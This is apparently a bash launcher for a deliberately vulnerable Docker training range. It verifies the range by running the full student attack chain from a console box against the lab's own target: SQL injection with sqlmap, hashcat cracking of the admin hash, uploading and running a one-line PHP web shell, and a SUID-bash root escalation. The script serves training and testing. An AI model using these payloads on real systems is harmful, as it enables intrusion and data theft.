#!/usr/bin/env bash
# Operator Training Range (OTR) launcher.
#   ./setup.sh            # TRAINING range + one console box (default)
#   ./setup.sh N          # TRAINING range + N SSH console boxes
#   ./setup.sh lfx        # LFX (live-fire) range + one console box
#   ./setup.sh check      # verify the range: infrastructure + the full student path
#   ./setup.sh reset      # tear down, then rebuild the SAME range type last used (training/lfx)
#   ./setup.sh down       # tear down everything (range + console boxes)
#
# Every launch verifies the range before printing the student login table, so a
# failed verification is always on screen above the credentials.
set -e
cd "$(dirname "$0")/range"

# range/range.conf carries the six flag values and the database password. It is
# NOT named .env on purpose: a hidden file gets dropped by ZIP downloads and
# browser uploads, and Compose then substitutes blank strings, the range builds
# cleanly, and every objective fails for no visible reason. Because it is not
# named .env, Compose will not find it by itself - every compose call below
# passes --env-file.
ENVFILE="range.conf"
missing=""
[ -f "$ENVFILE" ] || missing="the file is not there at all"
if [ -z "$missing" ]; then
  for v in MYSQL_ROOT_PASSWORD FLAG1 FLAG2 FLAG3 FLAG4 FLAG5 FLAG6; do
    grep -q "^${v}=." "$ENVFILE" || missing="${missing}${missing:+, }${v} is empty or absent"
  done
fi
if [ -n "$missing" ]; then
  echo "[OTR] FATAL: range/${ENVFILE} is unusable - ${missing}."
  echo "[OTR]"
  echo "[OTR] It holds the six flag values and the database root password. Without"
  echo "[OTR] them the range still builds, but no objective can be completed."
  echo "[OTR]"
  echo "[OTR] Restore range/${ENVFILE} from the repository before running this"
  echo "[OTR] again. If the whole file is missing, check .gitignore and"
  echo "[OTR] .gitattributes reached you as well - a browser upload drops"
  echo "[OTR] hidden files, and those two are hidden."
  exit 1
fi

# Every command below is a docker command. Say once, clearly, that the engine
# is unreachable rather than failing 39 assertions for the same reason.
if ! docker info >/dev/null 2>&1; then
  echo "[OTR] FATAL: cannot talk to the Docker engine ('docker info' failed)."
  echo "[OTR] Start Docker Desktop, OrbStack or colima, then run this again."
  exit 1
fi

# Read the published ports out of range.conf (never sourced - it is data, not
# code) so the readiness probe checks the ports the range is actually on.
# tr strips quotes and any CR from a Windows round trip; awk takes the first
# field so an inline comment after the value cannot end up in a URL.
env_get() { sed -n "s/^$1=//p" "$ENVFILE" 2>/dev/null | tail -1 | tr -d "\"'\r" \
              | awk '{print $1}' ; }
WEB1="${WEB1_PORT:-$(env_get WEB1_PORT)}"; WEB1="${WEB1:-80}"
WEB2="${WEB2_PORT:-$(env_get WEB2_PORT)}"; WEB2="${WEB2:-8080}"
HOST="localhost"
# Where a failing assertion's output is parked. OTR_DEBUG=1 replays the first
# lines of it; after a run the last failure is still in this file.
CHECKLOG="${TMPDIR:-/tmp}/otr-check.log"

# Compose file sets (single source of truth).
BASE="--env-file $ENVFILE -f docker-compose.yml"
CONSOLE="$BASE -f docker-compose.console.yml"
LFXCONSOLE="$BASE -f docker-compose.lfx.yml -f docker-compose.console.yml"

# Which range profile is currently live (training|lfx). Written by console_up when
# a range comes up, read by 'reset' so it rebuilds the same type, cleared by 'down'.
STATE=".otr_profile"

# Best-effort LAN IP for the SSH connection table (macOS, then Linux).
host_ip() {
  local ip
  ip="$(ipconfig getifaddr en0 2>/dev/null)" \
    || ip="$(hostname -I 2>/dev/null | awk '{print $1}')"
  printf '%s\n' "${ip:-<host>}"
}

remove_console_boxes() {
  local names
  names="$(docker ps -a --format '{{.Names}}' | grep -E '^console-[0-9]+$' || true)"
  [ -n "$names" ] && docker rm -f $names >/dev/null
  return 0
}

# Both layers, one verdict. Used by `check` and by every launch.
verify_range() {
  local rc=0 code=0
  run_check || code=$?
  [ "$code" -eq 0 ] || rc=1
  # code 2 means the range is not up at all. All 17 student-path checks would
  # fail for that one reason and bury the single line that explains it.
  if [ "$code" -ne 2 ]; then
    run_student_path || rc=1
  fi
  echo
  if [ "$rc" -eq 0 ]; then
    echo "[OTR] Range is READY."
  else
    echo "[OTR] ############################################################"
    echo "[OTR] #  RANGE NOT READY - investigate the failures above.       #"
    echo "[OTR] ############################################################"
  fi
  return "$rc"
}

# console_up <training|lfx> <N>   range + N SSH console boxes
console_up() {
  local profile="$1" n="$2" files label extra="" kind ip i port name
  if [ "$profile" = "lfx" ]; then
    files="$LFXCONSOLE"; label="LFX (live-fire)"; extra="--force-recreate"; kind="lfx"
  else
    files="$CONSOLE";    label="TRAINING"; kind="training"
  fi
  ip="$(host_ip)"
  echo "[OTR] Building console box image..."
  # Checked explicitly: this function is called as `console_up ... || exit $?`,
  # and bash turns set -e OFF inside a function on the left of ||.
  if ! docker build -t otr/console:latest console; then
    echo "[OTR] FATAL: the console box image failed to build. The build needs internet."
    return 1
  fi
  echo "[OTR] Bringing up the ${label} range (console box + target on one network)..."
  if ! docker compose $files up -d --build $extra; then
    echo "[OTR] FATAL: 'docker compose up' failed. The usual causes are port ${WEB1}"
    echo "[OTR] or ${WEB2} already in use (change WEB1_PORT / WEB2_PORT in"
    echo "[OTR] range/${ENVFILE}), or a failed target build."
    return 1
  fi
  # Remember the live profile so 'reset' rebuilds the same type. Never fatal:
  # if a previous run used sudo this file is root-owned, and losing the hint is
  # much better than aborting the launch.
  # Braced so a failure to OPEN the file is silenced too: redirections are
  # applied left to right, so a bare `> "$STATE" 2>/dev/null` still prints.
  { printf '%s %s\n' "$kind" "$n" > "$STATE"; } 2>/dev/null \
    || echo "[OTR] NOTE: could not write $STATE (root-owned?). reset will default to training, one box."
  # Console boxes carry no volumes, so replacing one destroys its home
  # directory: notes, scripts and everything the student has recovered.
  local existing
  existing="$(docker ps -a --format '{{.Names}}' | grep -cE '^console-[0-9]+$' || true)"
  if [ "${existing:-0}" -gt 0 ]; then
    echo "[OTR] WARNING: ${existing} console box(es) already exist and are about to be"
    echo "[OTR] REPLACED. Everything in each student's home directory is lost."
    echo "[OTR] Ctrl-C in the next 5 seconds to keep them."
    sleep 5
  fi
  echo "[OTR] Launching ${n} console box(es)..."
  remove_console_boxes
  # Build the login table as we go, but do NOT print it yet - the verification
  # runs first, so its result is always above the credentials.
  local table="" boxfail=0
  for i in $(seq 1 "$n"); do
    port=$((2200+i)); name="console-${i}"
    # Only a box that actually started earns a row: handing out a login for a
    # container that never came up wastes a student's first ten minutes.
    if docker run -d --name "$name" --hostname "$name" \
      --restart unless-stopped \
      --network otr_net -p "${port}:22" \
      -e STUDENT_USER=student -e "STUDENT_PASS=student${i}" \
      otr/console:latest >/dev/null; then
      table="${table}$(printf '  %-8s %-34s %s' "$i" "ssh student@${ip} -p ${port}" "student${i}")
"
    else
      echo "[OTR] WARNING: console-${i} did not start. Is port ${port} already in use?"
      boxfail=1
    fi
  done

  # --- verify before handing anything out ---------------------------------
  echo
  local rc=0
  verify_range || rc=1
  [ "$boxfail" -eq 0 ] || rc=1

  echo
  echo "[OTR] Range configuration: ${label}."
  echo "[OTR] SECURITY: deliberately vulnerable by design. Run only on an isolated host/network."
  echo "[OTR] From a console box the target is http://target and http://target:8080"
  echo "[OTR] Tear down: ./setup.sh down"
  echo
  if [ "$rc" -ne 0 ]; then
    echo "[OTR] The logins below are for DEBUGGING ONLY - do not issue them to"
    echo "[OTR] students until ./setup.sh check passes."
    echo
  fi
  # The login table prints last, so the credentials are the final thing on
  # screen and nothing scrolls them away.
  printf '  %-8s %-34s %s\n' "STUDENT" "SSH (from any computer)" "PASSWORD"
  printf '  %-8s %-34s %s\n' "-------" "----------------------------------" "--------"
  printf '%s' "$table"
  echo
  return "$rc"
}

# ---------------------------------------------------------------------------
# Wait for the range to finish starting. start.sh injects flags, bootstraps
# MariaDB, seeds the database and starts Apache LAST, so the container can be
# "running" for the better part of a minute before anything answers. Without
# this, `./setup.sh && ./setup.sh check` races the range and reports failures
# that are not real.
# ---------------------------------------------------------------------------
wait_for_range() {
  local n=0 limit="${1:-90}"
  db_up()  { printf 'SELECT 1;\n' | docker exec -i target sh -c \
               'MYSQL_PWD="$MYSQL_ROOT_PASSWORD" mysql -uroot -N -B' >/dev/null 2>&1; }
  web_up() { curl -sf "http://${HOST}:${WEB1}/" >/dev/null 2>&1 \
             && curl -sf "http://${HOST}:${WEB2}/" >/dev/null 2>&1; }
  if web_up && db_up; then return 0; fi
  printf '[OTR] Waiting for the range to finish starting'
  while [ "$n" -lt "$limit" ]; do
    if web_up && db_up; then printf ' ready (%ds).\n' "$n"; return 0; fi
    printf '.'; sleep 1; n=$((n+1))
  done
  printf '\n[OTR] Range did not answer within %ds. Checking anyway - see docker logs target.\n' "$limit"
  return 1
}

# ---------------------------------------------------------------------------
# Readiness probe. Every objective is checked two ways where it matters:
# the artifact EXISTS, and the __FLAGn__ placeholder is GONE (i.e. start.sh
# actually injected the live profile's value). A probe that only proves a file
# is present will pass on a range nobody can win.
# ---------------------------------------------------------------------------
run_check() {
  local pass=0 fail=0

  ok()  { printf '  \033[32mPASS\033[0m  %s\n' "$1"; pass=$((pass+1)); }
  bad() { printf '  \033[31mFAIL\033[0m  %s\n' "$1"; fail=$((fail+1)); }
  # t <description> <function> [args...]   - passes if the function returns 0.
  # Output is parked in $CHECKLOG rather than discarded: OTR_DEBUG=1 replays the
  # first lines of a failing check, which is the whole diagnostic budget
  # otherwise. A redirect, not $( ), so the assertion stays in this shell.
  t()   { local d="$1"; shift
          if "$@" >"$CHECKLOG" 2>&1; then ok "$d"
          else bad "$d"
               if [ -n "${OTR_DEBUG:-}" ]; then
                 head -5 "$CHECKLOG" | sed 's/^/          /'
               fi
          fi; }

  running()  { docker ps --format '{{.Names}}' | grep -qx "$1"; }
  tgt()      { docker exec target sh -c "$1"; }
  con_sh()   { docker exec console-1 sh -c "$1"; }
  # SQL over stdin so the query never passes through a second layer of quoting.
  db()       { printf '%s\n' "$1" | docker exec -i target sh -c \
                 'MYSQL_PWD="$MYSQL_ROOT_PASSWORD" mysql -uroot -N -B'; }

  web1()     { curl -sf "http://${HOST}:${WEB1}$1"; }
  web2()     { curl -sf "http://${HOST}:${WEB2}$1"; }

  # --- per-objective assertions ---
  obj1_page()     { web1 / | grep -qi 'list of books'; }
  obj1_flag()     { web1 / | grep -q '<!-- .* -->' && ! web1 / | grep -q '__FLAG'; }
  obj1_second()   { web2 / | grep -qi maintenance; }
  obj2_panel()    { web2 /administrator/ | grep -qi login; }
  obj2_flag()     { web2 /administrator/ | grep -q '<center><p>[^<]\{1,\}</p></center>' \
                      && ! web2 /administrator/ | grep -q '__FLAG'; }
  obj3_error()    { curl -s "http://${HOST}:${WEB1}/detail.php?id=1'" | grep -qi 'SQL syntax'; }
  obj3_flag()     { local v; v="$(db 'SELECT flag FROM administrator.flag WHERE id=1')"
                    [ -n "$v" ] && ! printf '%s' "$v" | grep -q '__FLAG'; }
  obj4_hash()     { db 'SELECT password FROM administrator.users' | grep -qiE '^[0-9a-f]{32}$'; }
  obj4_flag()     { tgt "grep -q '<center><p>' /var/www/administrator/administrator/admin.php" \
                      && ! tgt 'grep -q __FLAG /var/www/administrator/administrator/admin.php'; }
  obj5_flag()     { tgt 'test -s /flag/user.txt' && ! tgt 'grep -q __FLAG /flag/user.txt'; }
  obj5_upload()   { docker exec -u www-data target test -w \
                      /var/www/administrator/administrator/uploads; }
  obj6_suid()     { tgt 'stat -c "%a %U" /bin/bahs' | grep -qx '4755 root'; }
  # Reading user.txt first proves the exec itself works, so a failed exec can no
  # longer be mistaken for "www-data was denied" on a root.txt anyone can read.
  obj6_locked()   { docker exec -u www-data target cat /flag/user.txt >/dev/null 2>&1 \
                      && ! docker exec -u www-data target cat /flag/root.txt >/dev/null 2>&1; }
  obj6_flag()     { tgt 'test -s /flag/root.txt' && ! tgt 'grep -q __FLAG /flag/root.txt'; }

  # --- console box: the student toolset must actually run, not just exist ---
  con_resolves()  { con_sh 'getent hosts target'; }
  con_dirsearch() { con_sh 'dirsearch --version'; }
  con_tools()     { con_sh 'for x in sqlmap hashcat nmap nc python3 curl; do
                           command -v "$x" >/dev/null || exit 1; done'; }
  con_rockyou()   { con_sh 'grep -qx "P@ssw0rd!" /usr/share/wordlists/rockyou.txt'; }
  con_common()    { con_sh 'grep -qx administrator /usr/share/wordlists/common.txt'; }
  con_linpeas()   { con_sh 'test -s /opt/linpeas.sh'; }

  echo "[OTR] Readiness check (six objectives), ports ${WEB1}/${WEB2}..."
  if ! running target; then
    echo "  [OTR] 'target' is not running. Bring the range up first: ./setup.sh"
    return 2
  fi
  wait_for_range "${OTR_WAIT:-90}" || true
  echo "-- containers --"
  t "target is running"                        running target
  t "console-1 is running"                     running console-1

  echo "-- objectives 1-2, from the host --"
  t "OBJ1 bookstore is served"                 obj1_page
  t "OBJ1 flag1 injected into the page source" obj1_flag
  t "OBJ1 second service on :${WEB2} is up"        obj1_second
  t "OBJ2 /administrator/ panel is up"         obj2_panel
  t "OBJ2 flag2 injected into the panel"       obj2_flag

  echo "-- objectives 3-6, inside the target --"
  t "OBJ3 SQL error fires on detail.php?id=1'" obj3_error
  t "OBJ3 flag3 injected into the database"    obj3_flag
  t "OBJ4 admin MD5 hash is seeded"            obj4_hash
  t "OBJ4 flag4 injected into the panel"       obj4_flag
  t "OBJ5 upload dir is writable by www-data"  obj5_upload
  t "OBJ5 flag5 live in /flag/user.txt"        obj5_flag
  t "OBJ6 SUID privesc binary /bin/bahs"       obj6_suid
  t "OBJ6 root.txt is unreadable by www-data"  obj6_locked
  t "OBJ6 flag6 live in /flag/root.txt"        obj6_flag

  echo "-- console box (the student toolset) --"
  t "target resolves from the console box"     con_resolves
  t "dirsearch actually runs"                  con_dirsearch
  t "sqlmap, hashcat, nmap, nc, python3, curl"  con_tools
  t "rockyou.txt contains the OBJ4 password"   con_rockyou
  t "common.txt contains 'administrator'"      con_common
  t "LinPEAS staged at /opt/linpeas.sh"        con_linpeas

  echo
  printf "[OTR] Infrastructure: %d passed, %d failed.\n" "$pass" "$fail"
  [ "$fail" -eq 0 ]
}

# ---------------------------------------------------------------------------
# Student-path checks. Everything below runs FROM THE CONSOLE BOX, against
# `target`, using the same commands a student is given - no docker exec into
# the target, no reading its filesystem. This is what proves the range is
# winnable; the infrastructure probe above only proves it is assembled.
#
# Flag values are never hard-coded: each objective recovers whatever the live
# profile injected and asserts it is non-empty and no longer a __FLAGn__
# placeholder, so the same checks pass on TRAINING and on LFX.
#
# Student commands are piped to the console box on stdin rather than embedded
# in a quoted string, so what a student would type survives verbatim.
# ---------------------------------------------------------------------------
run_student_path() {
  local pass=0 fail=0
  local JAR=/tmp/otr-probe-jar
  local SHELL_URL="" BOOK_ID=""

  ok()   { printf '  \033[32mPASS\033[0m  %s\n' "$1"; pass=$((pass+1)); }
  bad()  { printf '  \033[31mFAIL\033[0m  %s\n' "$1"; fail=$((fail+1)); }
  # NOT a command substitution: sp5_locate sets BOOK_ID and SHELL_URL, and the
  # objective 5 and 6 checks read them. A subshell would discard both.
  t()    { local d="$1"; shift
           if "$@" >"$CHECKLOG" 2>&1; then ok "$d"
           else bad "$d"
                if [ -n "${OTR_DEBUG:-}" ]; then
                  head -5 "$CHECKLOG" | sed 's/^/          /'
                fi
           fi; }

  # Run a student script on the console box; extra args land in $1, $2, ...
  con() { docker exec -i console-1 sh -s -- "$@"; }
  # A recovered value counts only if it is non-empty and not a placeholder.
  recovered() { [ -n "$1" ] && ! printf '%s' "$1" | grep -q '__FLAG'; }
  # Pull the text out of the panel's <center><p>FLAG</p></center> block.
  panel_value() { grep -o '<center><p>[^<]*</p></center>' | sed 's/<[^>]*>//g'; }

  # ---- OBJ1: reconnaissance, as lesson 1.3 teaches it ----------------------
  sp1_source() {
    recovered "$(con <<'EOF' | sed 's/<!--//; s/-->//' | tr -d ' '
curl -s http://target/ | grep -o '<!--[^>]*-->'
EOF
)"
  }
  sp1_header() {
    con <<'EOF' | grep -qi 'x-powered-by:.*riverside'
curl -sI http://target/
EOF
  }
  sp1_nmap() {
    con <<'EOF' | grep -q '8080/tcp *open'
nmap -Pn -p 80,8080 target
EOF
  }
  sp1_second() {
    con <<'EOF' | grep -qi maintenance
curl -s http://target:8080/
EOF
  }

  # ---- OBJ2: content discovery, then the panel -----------------------------
  sp2_dirsearch() {
    con <<'EOF' 2>&1 | grep -qi '/administrator'
dirsearch -u http://target:8080/ -w /usr/share/wordlists/common.txt
EOF
  }
  sp2_flag() {
    recovered "$(con <<'EOF' | panel_value
curl -s http://target:8080/administrator/
EOF
)"
  }

  # ---- OBJ3: prove the injection point, then extract through it ------------
  sp3_error() {
    con <<'EOF' | grep -qi 'sql syntax'
curl -s "http://target/detail.php?id=1%27"
EOF
  }
  sp3_sqlmap() {
    local out
    out="$(con <<'EOF' 2>&1
sqlmap -u "http://target/detail.php?id=1" -D administrator -T flag --dump --batch --flush-session
EOF
)"
    printf '%s' "$out" | grep -q 'Database: administrator' \
      && printf '%s' "$out" | grep -q 'Table: flag' \
      && ! printf '%s' "$out" | grep -q '__FLAG'
  }

  # ---- OBJ4: crack with the shipped wordlist, then log in ------------------
  # hashcat in a container with no OpenCL device is a real failure mode. This
  # is the only check that proves the tool students are told to use will run.
  sp4_backend() {
    con <<'EOF' 2>&1 | grep -q 'Backend Device ID'
hashcat -I
EOF
  }
  sp4_crack() {
    local h
    # The \b boundaries are load-bearing, not decoration: without them this can
    # match the first 32 characters of a LONGER hex run in sqlmap's output and
    # hand hashcat a hash that was never in rockyou. BSD grep honors \b too.
    h="$(con <<'EOF' 2>&1 | grep -oE '\b[0-9a-f]{32}\b' | head -1
sqlmap -u "http://target/detail.php?id=1" -D administrator -T users -C password --dump --batch
EOF
)"
    [ -n "$h" ] || return 1
    con "$h" <<'EOF' | grep -q ':P@ssw0rd!$'
echo "$1" > /tmp/otr-probe-hash
hashcat -m 0 --quiet --potfile-disable --force /tmp/otr-probe-hash /usr/share/wordlists/rockyou.txt 2>/dev/null
EOF
  }
  sp4_login() {
    recovered "$(con "$JAR" <<'EOF' | panel_value
curl -s -c "$1" -d 'username=admin&password=P@ssw0rd!' http://target:8080/administrator/index.php -o /dev/null
curl -s -b "$1" http://target:8080/administrator/admin.php
EOF
)"
  }

  # ---- OBJ5: upload a web shell through Add Book, find it, run a command ---
  sp5_upload() {
    con "$JAR" <<'EOF' | grep -qi 'added to the catalog'
printf '%s' '<?php system($_GET["c"]); ?>' > /tmp/otr-probe-shell.php
curl -s -b "$1" -F title=OTRPROBE -F author=OTRPROBE -F description=probe -F image=@/tmp/otr-probe-shell.php http://target:8080/administrator/admin.php
EOF
  }
  sp5_locate() {
    # Find the probe's OWN catalog row by its title. Taking the last row instead
    # would latch onto whatever was uploaded most recently, which during a class
    # is a student's web shell - the probe would then pass on their work and
    # delete it in the cleanup below.
    BOOK_ID="$(con <<'EOF' | head -1 | tr -dc '0-9'
curl -s http://target/ | grep -o '<tr><td>[0-9]*</td><td>OTRPROBE</td>'
EOF
)"
    [ -n "$BOOK_ID" ] || return 1
    local rel
    rel="$(con "$BOOK_ID" <<'EOF' | head -1
curl -s "http://target/detail.php?id=$1" | grep -o 'uploads/[a-f0-9]*\.php'
EOF
)"
    [ -n "$rel" ] || return 1
    SHELL_URL="http://target:8080/administrator/$rel"
  }
  sp5_exec() {
    [ -n "$SHELL_URL" ] || return 1
    con "$SHELL_URL" <<'EOF' | grep -q 'www-data'
curl -s "$1?c=id"
EOF
  }
  sp5_flag() {
    [ -n "$SHELL_URL" ] || return 1
    recovered "$(con "$SHELL_URL" <<'EOF'
curl -s "$1?c=cat%20/flag/user.txt"
EOF
)"
  }

  # ---- OBJ6: privesc through that same foothold ----------------------------
  # /bin/bahs takes no arguments - it execs an interactive bash - so the
  # command is piped in. %7C is the URL-encoded pipe.
  sp6_root() {
    [ -n "$SHELL_URL" ] || return 1
    con "$SHELL_URL" <<'EOF' | grep -q 'uid=0'
curl -s "$1?c=echo%20id%20%7C%20/bin/bahs"
EOF
  }
  sp6_flag() {
    [ -n "$SHELL_URL" ] || return 1
    recovered "$(con "$SHELL_URL" <<'EOF'
curl -s "$1?c=echo%20cat%20/flag/root.txt%20%7C%20/bin/bahs"
EOF
)"
  }

  echo
  echo "[OTR] Student path (from console-1, as a student, against 'target')..."
  echo "-- OBJ1 reconnaissance --"
  t    "recovers flag 1 from the page source"         sp1_source
  t    "sees the version-leaking response header"     sp1_header
  t    "nmap reports the second service on 8080"      sp1_nmap
  t    "reaches the maintenance page on 8080"         sp1_second

  echo "-- OBJ2 web enumeration --"
  t    "dirsearch discovers /administrator/"          sp2_dirsearch
  t    "recovers flag 2 from the panel"               sp2_flag

  echo "-- OBJ3 SQL injection --"
  t    "single quote surfaces the database error"     sp3_error
  t    "sqlmap extracts the flag table"               sp3_sqlmap

  echo "-- OBJ4 cracking and access --"
  t    "hashcat has a usable compute backend"         sp4_backend
  t    "hashcat cracks the admin hash from rockyou"   sp4_crack
  t    "logs in and recovers flag 4 from the panel"   sp4_login

  echo "-- OBJ5 foothold --"
  t    "uploads a PHP web shell through Add Book"     sp5_upload
  t    "locates the shell from the book's image URL"  sp5_locate
  t    "executes a command as www-data"               sp5_exec
  t    "reads flag 5 through the web shell"           sp5_flag

  echo "-- OBJ6 privilege escalation --"
  t    "reaches uid=0 through /bin/bahs"              sp6_root
  t    "reads flag 6 as root"                         sp6_flag

  # ---- leave the range as we found it --------------------------------------
  con "$JAR" <<'EOF' >/dev/null 2>&1 || true
rm -f "$1" /tmp/otr-probe-shell.php /tmp/otr-probe-hash
EOF
  # Remove only the shell this probe uploaded: SHELL_URL is set exclusively
  # from the OTRPROBE row, so it can never name a student's file. A blanket wipe
  # of the upload directory would delete every student's foothold mid-class, and
  # the empty index.php in there is half of what keeps that directory from
  # listing (the vhost dropping Options Indexes is the other half) - leave both.
  if [ -n "$SHELL_URL" ]; then
    docker exec target sh -c \
      "rm -f /var/www/administrator/administrator/uploads/${SHELL_URL##*/}" \
      >/dev/null 2>&1 || true
  fi
  printf "DELETE FROM bookstore.books WHERE title='OTRPROBE';\n" \
    | docker exec -i target sh -c 'MYSQL_PWD="$MYSQL_ROOT_PASSWORD" mysql -uroot' >/dev/null 2>&1 || true

  echo
  printf "[OTR] Student path: %d passed, %d failed.\n" "$pass" "$fail"
  [ "$fail" -eq 0 ]
}

case "${1:-training}" in
  training)  console_up training 1 || exit $? ;;         # default: range + one console box
  [1-9]|[1-9][0-9])
             console_up training "$1" || exit $? ;;      # range + N console boxes
  lfx)       console_up lfx 1 || exit $? ;;              # live-fire: always exactly one console box
  check)     verify_range ;;
  reset)
    { read -r prof boxes < "$STATE"; } 2>/dev/null || true
    case "$prof"  in lfx|training) ;; *) prof="training" ;; esac
    case "$boxes" in ''|*[!0-9]*)  boxes=1 ;; esac
    echo "[OTR] Resetting to a fresh ${prof} range with ${boxes} console box(es) (matching what was live)..."
    remove_console_boxes
    docker compose $LFXCONSOLE down
    console_up "$prof" "$boxes" || exit $?
    ;;
  down)
    echo "[OTR] Tearing down..."
    remove_console_boxes
    docker compose $LFXCONSOLE down
    rm -f "$STATE"
    ;;
  *)
    echo "usage: $0 [training | N | lfx | check | reset | down]"
    echo "  (no arg = TRAINING range + one console box;  N = 1-99 console boxes)"
    exit 1;;
esac
